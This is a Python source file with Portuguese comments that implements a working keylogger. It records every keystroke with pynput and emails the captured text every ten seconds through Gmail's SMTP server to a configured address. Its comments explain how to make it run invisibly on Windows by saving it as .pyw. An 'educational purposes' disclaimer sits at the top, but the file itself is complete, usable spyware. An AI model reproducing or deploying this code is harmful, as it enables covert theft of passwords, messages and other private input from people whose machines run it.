# !!!!!!!!!!!!!! [ Esse projeto tem fins educacionais, não utilize em ambientes não controlados ]!!!!!!!!!!!!!!

# --------------- Não me responsabilizo pelo uso indevido deste projeto --------------------------

# para rodar esse código de forma "invisivel" para  usuários de windows, salvar o arquivo como .pyw

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# Configuração de e-mail

EMAIL_ORIGEM = "seu-email-aqui"
EMAIL_DESTINO = "seu-email-aqui"

# Gerar chave no Google Account Passwords
SENHA_EMAIL = "xxxx xxxx xxxx xxxx"

log = ""   # impede NameError

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Texto capturado!'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            print('Email enviado!!!')
        except Exception as e:
            print("Enviar erro: ", e)
        log = ""
    #Agendar envio com timer
    Timer(10, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError: 
        if key == keyboard.Key.space:
            log+=" "
        elif key == keyboard.Key.enter:
            log+=("\n")
        elif key == keyboard.Key.tab:
            log+=("\t")
        elif key == keyboard.Key.backspace:
            log+=("<")
        elif key == keyboard.Key.esc:
            log+=("[ESC]")
        else:
            pass

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()